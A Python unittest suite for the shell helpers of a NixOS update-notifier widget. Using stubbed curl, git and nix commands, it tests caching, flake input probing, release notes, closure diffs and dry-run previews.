import json
import os
import re
import shutil
import subprocess
import tempfile
import time
import unittest
import xml.etree.ElementTree as ET
from pathlib import Path

HELPERS = Path(__file__).resolve().parents[1] / "package/contents/tools/sh"


class HelperCase(unittest.TestCase):
    def setUp(self):
        self.temp = tempfile.TemporaryDirectory(prefix="nixdatifier-test-")
        self.root = Path(self.temp.name)
        self.env = dict(
            os.environ,
            XDG_CACHE_HOME=str(self.root / "cache"),
            XDG_RUNTIME_DIR=str(self.root),
        )
        self.bin = self.root / "bin"
        self.bin.mkdir()
        self.env["PATH"] = str(self.bin) + os.pathsep + os.environ["PATH"]

    def tearDown(self):
        self.temp.cleanup()

    def script(self, path, source):
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_text("#!/usr/bin/env bash\nset -eu\n" + source)
        path.chmod(0o755)
        return str(path)

    def run_helper(self, name, *args, env=None):
        return subprocess.run(
            [str(HELPERS / name), *args],
            check=False,
            env={**self.env, **(env or {})},
            text=True,
            capture_output=True,
            timeout=15,
        )


class Helpers(HelperCase):
    def test_sysinfo_distribution_detection(self):
        source = (HELPERS / "sysinfo").read_text()
        os_release = self.root / "os-release"
        marker = self.root / "NIXOS"
        helper = self.root / "sysinfo"
        helper.write_text(
            source.replace("/etc/os-release", str(os_release))
            .replace("/etc/NIXOS", str(marker))
            .replace("/run/current-system/nixos-version", str(self.root / "version"))
            .replace("/nix/var/nix/profiles/system", str(self.root / "system"))
        )
        helper.chmod(0o755)
        for distro, expected in [
            ("ubuntu", "0"),
            ("nixos", "1"),
            ('"nixos"', "1"),
            ("'nixos'", "1"),
            ("nixos-other", "0"),
        ]:
            with self.subTest(distro=distro):
                os_release.write_text("ID=" + distro + "\n")
                result = subprocess.run(
                    [str(helper)],
                    env=self.env,
                    text=True,
                    capture_output=True,
                    timeout=5,
                    check=False,
                )
                self.assertEqual(result.returncode, 0)
                fields = result.stdout.split("---")
                self.assertEqual(len(fields), 6)
                self.assertEqual(fields[5].strip(), expected)
        marker.touch()
        os_release.unlink()
        result = subprocess.run([str(helper)], env=self.env, text=True, capture_output=True, timeout=5, check=False)
        self.assertEqual(result.stdout.split("---")[5].strip(), "1")

    def test_cache_is_shared_across_install_paths_and_serialized(self):
        counter = self.root / "count"
        source = f"printf 'probe\\n' >> '{counter}'\nsleep .2\nprintf 'result'\n"
        a = self.script(self.root / "plasma/diskusage", source)
        b = self.script(self.root / "hyprland/diskusage", source)
        commands = [[str(HELPERS / "run"), "cached", "disk", "60", "--", helper] for helper in (a, b)]
        jobs = [subprocess.Popen(c, env=self.env, stdout=subprocess.PIPE, text=True) for c in commands]
        self.assertEqual([p.communicate(timeout=5)[0] for p in jobs], ["result", "result"])
        self.assertEqual(counter.read_text().splitlines(), ["probe"])

    def test_store_measurement_follows_store_changes_from_anywhere(self):
        counter = self.root / "count"
        probe = self.script(self.root / "diskusage", f"printf 'probe\\n' >> '{counter}'\nprintf 'r'\n")
        store = self.root / "store"
        store.mkdir()
        self.env["NIXDATIFIER_STORE_WATCH"] = str(store)

        def measure():
            self.run_helper("run", "cached", "disk", "21600", "--", probe)
            return len(counter.read_text().splitlines())

        def age_result(seconds):
            for f in (self.root / "cache/nixdatifier").glob("disk-*.result"):
                t = f.stat().st_mtime - seconds
                os.utime(f, (t, t))

        self.assertEqual(measure(), 1)
        age_result(3600)
        # Nothing changed: an hour-old result is still good.
        self.assertEqual(measure(), 1)
        # A rebuild or GC elsewhere touches the store: measured again.
        os.utime(store, (store.stat().st_mtime + 5,) * 2)
        self.assertEqual(measure(), 2)
        # But not again and again while the store keeps changing.
        os.utime(store, (store.stat().st_mtime + 5,) * 2)
        self.assertEqual(measure(), 2)

    def test_failed_reads_are_not_cached(self):
        broken = self.script(self.bin / "broken", "echo partial; exit 9\n")
        result = self.run_helper("run", "cached", "test", "60", "--", broken)
        self.assertEqual(result.returncode, 9)
        self.assertEqual(list((self.root / "cache/nixdatifier").glob("*.result")), [])

    def test_homepages_are_parsed_as_one_batch(self):
        names = [f"fixture-package-{n}" for n in range(200)]
        payload = self.root / "homepages.json"
        payload.write_text(json.dumps({n: f"https://example.org/{n}" for n in names}))
        self.script(self.bin / "nix", f"cat '{payload}'\n")
        self.script(self.bin / "find", "exit 0\n")
        import shutil

        real_jq = shutil.which("jq")
        calls = self.root / "jq-calls"
        self.script(self.bin / "jq", f"echo call >> '{calls}'; exec '{real_jq}' \"$@\"\n")
        result = self.run_helper("meta", *names)
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            result.stdout.splitlines(),
            [f"{n}\thttps://example.org/{n}\tnixpkgs" for n in names],
        )
        self.assertEqual(len(calls.read_text().splitlines()), 2)

    def test_partial_flake_check_retries_without_caching_failure(self):
        counter = self.root / "probes"
        helper = self.script(
            self.bin / "flake-probe",
            f"""
if [[ ! -f '{counter}' ]]; then
    touch '{counter}'
    printf 'nixpkgs\\tunreachable\\told\\t\\t0\\turl\\n'
else
    printf 'nixpkgs\\tok\\told\\tnew\\t0\\turl\\n'
fi
""",
        )
        args = ("cached", "flake:test", "30", "--", helper)
        first = self.run_helper("run", *args)
        self.assertIn("\tunreachable\t", first.stdout)
        self.assertEqual(list((self.root / "cache/nixdatifier").glob("*.result")), [])
        second = self.run_helper("run", *args)
        self.assertIn("\tok\t", second.stdout)
        # Previously installed versions may have left failed cached results.
        result_file = next((self.root / "cache/nixdatifier").glob("*.result"))
        result_file.write_text(first.stdout)
        self.assertIn("\tok\t", self.run_helper("run", *args).stdout)

    def test_github_probe_uses_direct_commit_and_falls_back_to_git(self):
        old, new = "a" * 40, "b" * 40
        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "nodes": {
                        "root": {"inputs": {"nixpkgs": "nixpkgs"}},
                        "nixpkgs": {
                            "original": {
                                "type": "github",
                                "owner": "NixOS",
                                "repo": "nixpkgs",
                                "ref": "branch/with-slash",
                            },
                            "locked": {"rev": old, "lastModified": 1},
                        },
                    }
                }
            )
        )
        args = self.root / "curl-args"
        git_called = self.root / "git-called"
        self.script(
            self.bin / "curl",
            f"printf '%s\\n' \"$@\" > '{args}'\n"
            f'printf \'[{{"sha":"{new}","commit":{{"committer":{{"date":"2026-10-15T02:17:34Z"}}}}}}]\'\n',
        )
        self.script(
            self.bin / "git",
            f"touch '{git_called}'; printf '{new}\\trefs/heads/test\\n'\n",
        )
        result = self.run_helper("flake-probe", str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn(f"\tok\t{old}\t{new}\t", result.stdout)
        self.assertIn("/commits?per_page=1&sha=branch%2Fwith-slash", args.read_text())
        self.assertTrue(result.stdout.split("\n")[0].endswith("\t1792030654"), result.stdout)
        self.assertFalse(git_called.exists())
        self.script(self.bin / "curl", "exit 22\n")
        result = self.run_helper("flake-probe", str(self.root))
        self.assertIn(f"\tok\t{old}\t{new}\t", result.stdout)
        self.assertTrue(git_called.exists())
        self.script(self.bin / "git", "exit 128\n")
        self.assertIn("\tunreachable\t", self.run_helper("flake-probe", str(self.root)).stdout)
        self.script(
            self.bin / "git",
            "echo 'Could not resolve host: github.com' >&2; exit 128\n",
        )
        self.assertIn("DNS lookup failed", self.run_helper("flake-probe", str(self.root)).stdout)
        self.script(self.bin / "git", "exit 124\n")
        self.assertIn("timed out after 40s", self.run_helper("flake-probe", str(self.root)).stdout)

    def test_tarball_probe_compares_content_and_reports_failures(self):
        url = "https://example.org/nixpkgs/nixos-unstable.tar.zst"
        locked_url = "https://example.org/nixpkgs/revision.tar.zst"
        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "root": "config",
                    "nodes": {
                        "config": {"inputs": {"nixpkgs": "nixpkgs"}},
                        "nixpkgs": {
                            "original": {"type": "tarball", "url": url},
                            "locked": {"type": "tarball", "narHash": "sha256-old", "lastModified": 1},
                        },
                    },
                }
            )
        )
        payload = self.root / "metadata.json"
        args = self.root / "nix-args"
        self.script(self.bin / "nix", f"printf '%s\\n' \"$@\" > '{args}'; cat '{payload}'\n")
        self.script(self.bin / "git", "exit 99\n")
        for content_hash, status in (("sha256-old", "unchanged"), ("sha256-new", "ok")):
            with self.subTest(status=status):
                payload.write_text(json.dumps({"locked": {"narHash": content_hash, "url": locked_url}}))
                result = self.run_helper("flake-probe", str(self.root))
                self.assertEqual(result.returncode, 0, result.stderr)
                fields = result.stdout.strip().split("\t")
                self.assertEqual(fields[:6], ["nixpkgs", status, "sha256-old", content_hash, "1", url])
                self.assertEqual(fields[6], locked_url)
                self.assertEqual(
                    args.read_text().splitlines(),
                    [
                        "flake",
                        "metadata",
                        "--refresh",
                        "--json",
                        "--no-write-lock-file",
                        url,
                    ],
                )
        for response in ("exit 1", "echo invalid", "echo '{}'"):
            self.script(self.bin / "nix", response + "\n")
            result = self.run_helper("flake-probe", str(self.root))
            self.assertIn("\tunreachable\t", result.stdout)
            self.assertIn("Could not resolve tarball metadata", result.stdout)

    def test_wrapper_flake_reports_nested_inputs(self):
        def node(owner, repo, rev):
            return {
                "original": {"type": "github", "owner": owner, "repo": repo},
                "locked": {"type": "github", "owner": owner, "repo": repo, "rev": rev, "lastModified": 1},
            }

        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "root": "root",
                    "nodes": {
                        "root": {"inputs": {"nix-config": "nix-config"}},
                        "nix-config": {
                            **node("me", "nix-config", "c" * 40),
                            "inputs": {"nixpkgs": "nixpkgs", "hm": ["nix-config", "nixpkgs"]},
                        },
                        "nixpkgs": node("NixOS", "nixpkgs", "a" * 40),
                    },
                }
            )
        )
        self.script(self.bin / "curl", f'echo \'[{{"sha":"{"a" * 40}"}}]\'\n')
        out = self.run_helper("flake-probe", str(self.root)).stdout
        names = sorted(line.split("\t")[0] for line in out.splitlines())
        self.assertEqual(names, ["nix-config", "nix-config/nixpkgs"])

    def test_path_wrapper_resolves_follows_without_duplicate_requests(self):
        old, new = "a" * 40, "b" * 40
        dependency = {
            "original": {"type": "github", "owner": "o", "repo": "r"},
            "locked": {"rev": old},
            "inputs": {"deeper": "deep"},
        }
        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "root": "config",
                    "nodes": {
                        "config": {
                            "inputs": {
                                "wrapper": "local",
                                "direct": ["wrapper", "dep"],
                                "alias": ["direct"],
                            }
                        },
                        "local": {
                            "original": {"type": "path", "path": "./public"},
                            "locked": {"type": "path", "path": "./public"},
                            "inputs": {"dep": "dependency", "alias": ["direct"]},
                        },
                        "dependency": dependency,
                        "deep": dependency,
                    },
                }
            )
        )
        calls = self.root / "requests"
        self.script(self.bin / "curl", f"echo request >> '{calls}'; echo '[{{\"sha\":\"{new}\"}}]'\n")
        self.script(self.bin / "git", "exit 99\n")
        result = self.run_helper("flake-probe", str(self.root))
        self.assertEqual(result.returncode, 0, result.stderr)
        rows = {fields[0]: fields for fields in (line.split("\t") for line in result.stdout.splitlines())}
        self.assertEqual(set(rows), {"wrapper", "direct"})
        self.assertEqual(rows["direct"][1:4], ["ok", old, new])
        self.assertEqual(calls.read_text().splitlines(), ["request"])

    def _tarball_lock(self):
        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "root": "root",
                    "nodes": {
                        "root": {"inputs": {"nixpkgs": "nixpkgs"}},
                        "nixpkgs": {
                            "original": {"type": "tarball", "url": "https://c.example/nixexprs.tar.xz"},
                            "locked": {
                                "type": "tarball",
                                "url": "https://r.example/nixos-1.abc1234/nixexprs.tar.xz?lastModified=1&narHash=x",
                                "narHash": "sha256-old",
                                "lastModified": 1,
                            },
                        },
                    },
                }
            )
        )

    def test_tarball_cheap_check_avoids_downloading(self):
        self._tarball_lock()
        self.script(self.bin / "nix", "exit 99\n")  # must not be needed
        locked = "https://r.example/nixos-1.abc1234/nixexprs.tar.xz"
        newer = "https://r.example/nixos-2.def5678/nixexprs.tar.xz"
        for link, effective, status in (
            (locked, locked, "unchanged"),
            (newer, newer, "ok"),
            (newer, "https://cdn.example/x", "ok"),  # the immutable marker wins over the final hop
            (locked + "?edition=2", locked + "?edition=2", "ok"),  # a server's own query selects another archive
            ("", locked, "unchanged"),  # no marker, but we landed on the locked archive
        ):
            with self.subTest(status=status, link=link, effective=effective):
                header = f"Link: <{link}>; rel=immutable\\n" if link else ""
                self.script(
                    self.bin / "curl",
                    f"printf 'HTTP/2 302\\n{header}\\n__EFFECTIVE__%s\\n' '{effective}'\n",
                )
                fields = self.run_helper("flake-probe", str(self.root)).stdout.strip().split("\t")
                self.assertEqual(fields[1], status)

    def test_tarball_channel_update_reports_git_rev_and_date(self):
        self._tarball_lock()  # an older lock without "rev"
        self.script(self.bin / "nix", "exit 99\n")
        rev = "26f4107e47e3ad0ffd0db220469ba83b6f6d96e8"
        link = f"https://r.example/nixos-2.26f4107e47e3/nixexprs.tar.zst?rev={rev}&lastModified=1792030654"
        self.script(
            self.bin / "curl",
            f'printf \'HTTP/2 302\\nlink: <{link}>; rel="immutable"\\n\\nHTTP/2 200\\n'
            "last-modified: Fri, 16 Oct 2026 05:20:25 GMT\\n\\n__EFFECTIVE__%s\\n' x\n",
        )
        fields = self.run_helper("flake-probe", str(self.root)).stdout.rstrip("\n").split("\t")
        self.assertEqual(fields[1:4], ["ok", "abc1234", rev])
        self.assertEqual(fields[8], "1792030654")  # what Nix will lock, not the upload time

    def test_tarball_cheap_check_falls_back_when_unsure(self):
        self._tarball_lock()
        self.script(self.bin / "nix", 'echo \'{"locked": {"narHash": "sha256-old"}}\'\n')
        for curl in (
            "exit 22",  # HTTP error or dead connection
            "printf 'HTTP/2 302\\n\\n__EFFECTIVE__%s\\n' https://elsewhere.example/mutable.tar.xz",  # no marker
        ):
            with self.subTest(curl=curl):
                self.script(self.bin / "curl", curl + "\n")
                fields = self.run_helper("flake-probe", str(self.root)).stdout.strip().split("\t")
                self.assertEqual(fields[1], "unchanged")  # decided by Nix's content hash instead

    def test_tarball_checks_can_be_disabled(self):
        self._tarball_lock()
        self.script(self.bin / "nix", "exit 99\n")
        self.script(self.bin / "curl", "exit 99\n")
        out = self.run_helper("flake-probe", str(self.root), env={"FLAKE_PROBE_TARBALLS": "0"}).stdout
        self.assertEqual(out.split("\t")[1], "pinned")

    def test_deep_mode_walks_transitive_inputs(self):
        def node(repo, inputs=None):
            n = {
                "original": {"type": "github", "owner": "o", "repo": repo},
                "locked": {"type": "github", "owner": "o", "repo": repo, "rev": "a" * 40, "lastModified": 1},
            }
            return {**n, "inputs": inputs} if inputs else n

        (self.root / "flake.lock").write_text(
            json.dumps(
                {
                    "root": "root",
                    "nodes": {
                        "root": {"inputs": {"a": "a", "b": "b"}},
                        "a": node("a", {"c": "c"}),
                        "b": node("b"),
                        "c": node("c", {"d": "d"}),
                        "d": node("d"),
                    },
                }
            )
        )
        self.script(self.bin / "curl", "echo " + "a" * 40 + "\n")
        names = lambda env: sorted(  # noqa: E731
            line.split("\t")[0] for line in self.run_helper("flake-probe", str(self.root), env=env).stdout.splitlines()
        )
        self.assertEqual(names({}), ["a", "b"])
        self.assertEqual(names({"FLAKE_PROBE_DEEP": "1"}), ["a", "a/c", "a/c/d", "b"])

    def test_ignored_inputs_are_not_probed(self):
        def node(repo):
            return {
                "original": {"type": "github", "owner": "o", "repo": repo},
                "locked": {"type": "github", "owner": "o", "repo": repo, "rev": "a" * 40, "lastModified": 1},
            }

        names_in = ["nur", "nixpkgs", "private-a", "private-b"]
        nodes = {"root": {"inputs": {n: n for n in names_in}}, **{n: node(n) for n in names_in}}
        (self.root / "flake.lock").write_text(json.dumps({"root": "root", "nodes": nodes}))
        self.script(self.bin / "curl", "echo " + "a" * 40 + "\n")

        def lines(env):
            out = self.run_helper("flake-probe", str(self.root), env=env).stdout
            return [ln.split("\t") for ln in out.splitlines()]

        names = lambda env: sorted(f[0] for f in lines(env) if f[1] != "ignored")  # noqa: E731
        skipped = lambda env: sorted(f[0] for f in lines(env) if f[1] == "ignored")  # noqa: E731
        self.assertEqual(skipped({"NIXDATIFIER_IGNORE_INPUTS": "nur"}), ["nur"])
        self.assertEqual(names({}), ["nixpkgs", "nur", "private-a", "private-b"])
        self.assertEqual(names({"NIXDATIFIER_IGNORE_INPUTS": "nur"}), ["nixpkgs", "private-a", "private-b"])
        self.assertEqual(names({"NIXDATIFIER_IGNORE_INPUTS": "nur, private-*"}), ["nixpkgs"])

    def test_deep_mode_has_no_depth_limit(self):
        nodes = {"root": {"inputs": {"n0": "n0"}}}
        for i in range(12):
            nodes[f"n{i}"] = {
                "original": {"type": "github", "owner": "o", "repo": f"r{i}"},
                "locked": {"type": "github", "rev": "a" * 40, "lastModified": 1},
                "inputs": {f"n{i + 1}": f"n{i + 1}"} if i < 11 else {},
            }
        (self.root / "flake.lock").write_text(json.dumps({"root": "root", "nodes": nodes}))
        self.script(self.bin / "curl", "echo " + "a" * 40 + "\n")
        out = self.run_helper("flake-probe", str(self.root), env={"FLAKE_PROBE_DEEP": "1"}).stdout
        self.assertEqual(len(out.splitlines()), 12)

    def test_release_notes_lists_new_releases_and_commits(self):
        old, new = "a" * 40, "b" * 40
        commits = [
            {
                "sha": new,
                "html_url": "https://github.com/o/r/commit/" + new,
                "author": {"login": "dev"},
                "commit": {
                    "message": "fix: thing\n\nlong body",
                    "committer": {"date": "2026-02-02T00:00:00Z"},
                },
            },
            {
                "sha": old,
                "html_url": "",
                "author": None,
                "commit": {
                    "message": "old",
                    "committer": {"date": "2026-01-01T00:00:00Z"},
                },
            },
        ]
        releases = [
            {
                "tag_name": "v2",
                "name": "",
                "draft": False,
                "prerelease": False,
                "published_at": "2026-02-01T00:00:00Z",
                "html_url": "u2",
                "body": "## Notes ##\r\n<!-- x -->hi `code`",
            },
            {
                "tag_name": "draft",
                "draft": True,
                "published_at": "2026-02-01T00:00:00Z",
            },
            {"tag_name": "v1", "draft": False, "published_at": "2025-12-01T00:00:00Z"},
        ]
        (self.root / "commits.json").write_text(json.dumps(commits))
        (self.root / "releases.json").write_text(json.dumps(releases))
        log = self.root / "curl-log"
        self.script(
            self.bin / "curl",
            f"""
url="${{@: -1}}"; out=""; hdr=""
while [ $# -gt 0 ]; do
    case "$1" in -o) out="$2"; shift ;; -D) hdr="$2"; shift ;; esac
    shift
done
echo "$url" >> '{log}'
case "$url" in
    *"/commits?"*) cp '{self.root}/commits.json' "$out"; printf 'link: <x>; rel="next"\r\n' > "$hdr" ;;
    *) cp '{self.root}/releases.json' "$out"; : > "$hdr" ;;
esac
printf 200
""",
        )
        since = "1767225600"  # 2026-01-01T00:00:00Z, the old revision's date
        result = self.run_helper("release-notes", "https://github.com/o/r.git", old, new, since)
        self.assertEqual(result.returncode, 0, result.stderr)
        data = json.loads(result.stdout)
        self.assertEqual(data["compareUrl"], f"https://github.com/o/r/compare/{old}...{new}")
        self.assertEqual([r["tag"] for r in data["releases"]], ["v2"])
        self.assertEqual(data["releases"][0]["body"], "**Notes**\nhi code")
        self.assertEqual([c["message"] for c in data["commits"]], ["fix: thing"])
        self.assertTrue(data["moreCommits"])
        self.assertIn(f"sha={new}&since=2026-01-01T00:00:01Z", log.read_text())

        self.script(
            self.bin / "curl",
            """
while [ $# -gt 0 ]; do [ "$1" = -D ] && printf 'x-ratelimit-remaining: 0\r\n' > "$2"; shift; done
printf 403
""",
        )
        result = self.run_helper("release-notes", "https://github.com/o/r", old, new, since)
        self.assertNotEqual(result.returncode, 0)
        self.assertIn("rate limit", result.stderr)

        gitlab = json.loads(
            self.run_helper("release-notes", "git+https://gitlab.com/g/sub/r.git", old, new, "0").stdout
        )
        self.assertEqual(gitlab["compareUrl"], f"https://gitlab.com/g/sub/r/-/compare/{old}...{new}")
        other = json.loads(self.run_helper("release-notes", "https://git.sr.ht/~u/r", old, new, "0").stdout)
        self.assertEqual(other["compareUrl"], "")

    def test_change_counts_use_closure_direction_and_reuse_cache(self):
        args = self.root / "count-args"
        self.script(
            self.bin / "nix",
            f"printf '%s\\n' \"$@\" >> '{args}'\n"
            + "printf '\\033[32mone: ∅ → 1.0, +2 KiB\\033[0m\\n'\n"
            + "printf 'two: 2.0 → ∅, -3 MiB\\nthree: 1.0 → 2.0, +1 MiB\\nfour: 3.1 -> 3.2\\n'\n",
        )
        for _ in range(2):
            result = self.run_helper(
                "run",
                "cached",
                "generation-counts",
                "604800",
                "--",
                str(HELPERS / "change-counts"),
                "/nix/store/new",
                "/nix/store/old",
            )
            self.assertEqual(result.returncode, 0, result.stderr)
            self.assertEqual(
                json.loads(result.stdout),
                {
                    "added": 1,
                    "removed": 1,
                    "changed": 2,
                    "addedBytes": 2048,
                    "removedBytes": 3145728,
                },
            )
        self.assertEqual(
            args.read_text().splitlines(),
            [
                "--extra-experimental-features",
                "nix-command flakes",
                "store",
                "diff-closures",
                "/nix/store/old",
                "/nix/store/new",
            ],
        )

    def test_change_count_failure_and_identical_closures(self):
        self.script(self.bin / "nix", "echo 'closure missing' >&2; exit 8\n")
        result = self.run_helper("change-counts", "/nix/store/new", "/nix/store/old")
        self.assertEqual(result.returncode, 8)
        self.assertEqual(result.stdout, "")
        result = self.run_helper("change-counts", "/nix/store/same", "/nix/store/same")
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertEqual(
            json.loads(result.stdout),
            {
                "added": 0,
                "removed": 0,
                "changed": 0,
                "addedBytes": 0,
                "removedBytes": 0,
            },
        )

    def test_conflicting_mutation_is_rejected(self):
        started = self.root / "started"
        blocker = self.script(self.bin / "blocker", f"touch '{started}'; sleep 1\n")
        job = subprocess.Popen([str(HELPERS / "run"), "mutate", "--", blocker], env=self.env)
        try:
            for _ in range(100):
                if started.exists():
                    break
                time.sleep(0.01)
            result = self.run_helper("run", "mutate", "--", "true")
            self.assertEqual(result.returncode, 75)
        finally:
            job.wait(timeout=3)

    def test_terminal_reports_real_failure_and_preserves_quoted_workdir(self):
        work = self.root / "flake's directory"
        work.mkdir()
        user_shell = self.script(self.bin / "test-shell", 'exec bash --noprofile --norc -c "$2"\n')
        self.script(self.bin / "getent", f"printf 'test:x:1:1:Test:/tmp:{user_shell}\\n'\n")
        terminal = self.script(self.bin / "test-terminal", 'shift; exec setsid "$@"\n')
        result = self.run_helper("terminal", terminal, str(work), "pwd > actual-dir; exit 37")
        self.assertEqual(result.returncode, 37, result.stderr)
        self.assertEqual((work / "actual-dir").read_text().strip(), str(work))

    def test_work_ahead_needs_memory_and_mains_power(self):
        memory = self.root / "meminfo"
        battery = self.root / "power" / "BAT0"
        battery.mkdir(parents=True)
        env = {"NIXDATIFIER_MEMINFO": str(memory), "NIXDATIFIER_POWER": str(battery.parent)}

        def ahead():
            return self.run_helper("run", "ahead", "--", "bash", "-c", "ps -o ni= -p $$; exit 3", env=env)

        memory.write_text("MemAvailable:   20000000 kB\n")
        (battery / "status").write_text("Charging\n")
        result = ahead()
        self.assertEqual((result.returncode, result.stdout.strip()), (3, "19"), result.stderr)
        (battery / "status").write_text("Discharging\n")
        self.assertEqual(ahead().returncode, 75)
        (battery / "scope").write_text("Device\n")  # a wireless mouse
        self.assertEqual(ahead().returncode, 3)
        memory.write_text("MemAvailable:   3000000 kB\n")
        self.assertEqual(ahead().returncode, 75)

    def test_dry_preview_never_writes_lockfile(self):
        args = self.root / "nix-args"
        self.script(self.bin / "nix-store", "exit 0\n")
        self.script(self.bin / "nix", f"printf '%s\\n' \"$@\" > '{args}'\nexit 0\n")
        work = self.root / "flake directory"
        work.mkdir()
        lock = work / "flake.lock"
        lock.write_text("original")
        result = self.run_helper(
            "dry-run-preview",
            str(work),
            "nixpkgs",
            "github:NixOS/nixpkgs/revision",
            "auto",
        )
        self.assertEqual(result.returncode, 0, result.stderr)
        self.assertIn("--no-write-lock-file", args.read_text().splitlines())
        self.assertEqual(lock.read_text(), "original")

    def test_dry_preview_summarises_download_and_builds(self):
        self.script(self.bin / "nix-store", "exit 0\n")
        dry_run = (
            "these 2 derivations will be built:\n"
            "  /nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-foo-1.2.drv\n"
            "  /nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-nixos-system-host-26.05.drv\n"
            "these 2 paths will be fetched (496.8 MiB download, 1.5 GiB unpacked):\n"
            "  /nix/store/cccccccccccccccccccccccccccccccc-firefox-150.0\n"
            "  /nix/store/dddddddddddddddddddddddddddddddd-hello-2.12\n"
        )
        (self.root / "dry-run.txt").write_text(dry_run)
        self.script(self.bin / "nix", f"cat '{self.root / 'dry-run.txt'}' >&2\n")
        work = self.root / "flake"
        work.mkdir()
        result = self.run_helper("dry-run-preview", str(work), "nixpkgs", "github:NixOS/nixpkgs/rev", "host")
        self.assertEqual(result.returncode, 0, result.stderr)
        lines = result.stdout.splitlines()
        self.assertEqual(lines[0], "SUMMARY\t520932557\t1610612736\t2\t2")
        self.assertIn("build\tfoo\t\t1.2", lines)
        self.assertIn("fetch\tfirefox\t\t150.0", lines)
        # The evaluated system, for the vulnerability comparison; never a package row.
        self.assertIn("TOPLEVEL\t/nix/store/bbbbbbbbbbbbbbbbbbbbbbbbbbbbbbbb-nixos-system-host-26.05.drv", lines)
        self.assertFalse(any(line.split("\t")[1:2] == ["nixos-system-host"] for line in lines))

        # A single path, no size nix could print: sizes stay unknown, counts do not.
        (self.root / "dry-run.txt").write_text(
            "this derivation will be built:\n  /nix/store/aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-foo-1.2.drv\n"
            "these paths will be fetched:\n  /nix/store/cccccccccccccccccccccccccccccccc-firefox-150.0\n"
        )
        result = self.run_helper("dry-run-preview", str(work), "nixpkgs", "github:NixOS/nixpkgs/rev", "host")
        self.assertEqual(result.stdout.splitlines()[0], "SUMMARY\t\t\t1\t1")

    def fake_closure(self, root="aaaaaaaaaaaaaaaaaaaaaaaaaaaaaaaa-nixos-system-host-26.05"):
        """A small system closure for the why helper: nix-store answers --graph and --size."""
        h = lambda c, name: c * 32 + "-" + name  # noqa: E731
        nodes = {
            "R": root,
            "SP": h("b", "system-path"),
            "E": h("c", "etc"),
            "SU": h("d", "system-units"),
            "UF": h("e", "unit-foo.service"),
            "P": h("f", "btrfs-progs-6.19"),
            "L": h("g", "zstd-1.5.7"),
            "L2": h("h", "zstd-1.5.7-bin"),
            "RS": h("i", "rsync-3.5.0"),
        }
        edges = [
            ("SP", "R"),
            ("E", "R"),
            ("SU", "E"),
            ("UF", "SU"),
            ("P", "SP"),
            ("L", "P"),
            ("L", "UF"),
            ("L2", "SP"),
            ("RS", "R"),
            ("L", "RS"),
        ]
        graph = "digraph G {\n" + "".join(f'"{nodes[a]}" -> "{nodes[b]}" [color = "red"];\n' for a, b in edges) + "}\n"
        (self.root / "graph.dot").write_text(graph)
        self.script(
            self.bin / "nix-store",
            f"""case "$*" in *--graph*) cat '{self.root / "graph.dot"}' ;; *--size*) shift 2; for p; do echo 1024; done ;; esac\n""",
        )
        return {k: "/nix/store/" + v for k, v in nodes.items()}

    def why_rows(self, *args):
        result = self.run_helper("why", "--compute", *args)
        self.assertEqual(result.returncode, 0, result.stderr)
        return [line.split("\t") for line in result.stdout.splitlines()]

    def test_why_finds_the_shortest_chain_and_its_origin(self):
        n = self.fake_closure()
        rows = self.why_rows(n["R"], "zstd", "ε", "")
        self.assertIn(["TARGET", n["L"]], rows)  # the main output, not zstd-…-bin
        self.assertIn(["ALSO", n["L2"]], rows)
        chains = [r for r in rows if r[0] == "CHAIN"]
        self.assertEqual(chains, [["CHAIN", "system", n["RS"], n["R"], n["RS"], n["L"]]])
        self.assertIn(["SIZE", n["L"], "1024"], rows)

    def test_why_all_lists_one_chain_per_origin_shortest_first(self):
        n = self.fake_closure()
        rows = self.why_rows(n["R"], n["L"], "ε", "all")
        self.assertIn(["COUNT", "3"], rows)
        chains = [r[1:3] for r in rows if r[0] == "CHAIN"]
        self.assertEqual(chains, [["system", n["RS"]], ["package", n["P"]], ["service", n["UF"]]])
        service = next(r for r in rows if r[0] == "CHAIN" and r[1] == "service")
        self.assertEqual(service[3:], [n["R"], n["E"], n["SU"], n["UF"], n["L"]])

    def test_why_name_version_and_missing_packages(self):
        n = self.fake_closure()
        rows = self.why_rows(n["R"], "btrfs-progs", "6.19", "")
        self.assertIn(["CHAIN", "package", n["P"], n["R"], n["SP"], n["P"]], rows)
        self.assertEqual(self.why_rows(n["R"], "firefox", "ε", ""), [["NONE", "not in this system closure"]])
        # zstd-1.5.7 with the version: the exact name only, so no -bin match
        rows = self.why_rows(n["R"], "zstd", "1.5.7", "")
        self.assertNotIn(["ALSO", n["L2"]], rows)

    def test_settings_agree_across_hosts(self):
        """main.xml, Settings.qml, the Hyprland adapter, the editor schema and
        the Plasma config page must declare the same keys and defaults."""
        repo = HELPERS.parents[3]
        ui = repo / "package/contents/ui"
        ns = {"k": "http://www.kde.org/standards/kcfg/1.0"}
        xml = {}
        for entry in ET.parse(repo / "package/contents/config/main.xml").getroot().iterfind(".//k:entry", ns):
            kind, text = entry.get("type"), entry.findtext("k:default", "", ns) or ""
            xml[entry.get("name")] = (
                text == "true"
                if kind == "Bool"
                else int(text)
                if kind == "Int"
                else float(text)
                if kind == "Double"
                else text
            )

        def qml_defaults(source):
            found = {}
            for kind, name, value in re.findall(
                r"^\s*property (bool|int|real|string|color) (\w+): (.+)$", source, re.M
            ):
                found[name] = float(json.loads(value)) if kind == "real" else json.loads(value)
            return found

        host_only = {"pillMode", "popupPosition", "panelEdgeOffset", "panelSideOffset"}
        settings = qml_defaults((ui / "Settings.qml").read_text())
        shell = (repo / "hyprland/NixdatifierShell.qml").read_text()
        adapter = qml_defaults(shell[shell.index("id: cfg") : shell.index("App.Settings")])
        schema = set(re.findall(r'"key": "(\w+)"', (ui / "SettingsSchema.js").read_text()))
        aliases = set(re.findall(r"cfg_(\w+):", (ui / "configGeneral.qml").read_text()))
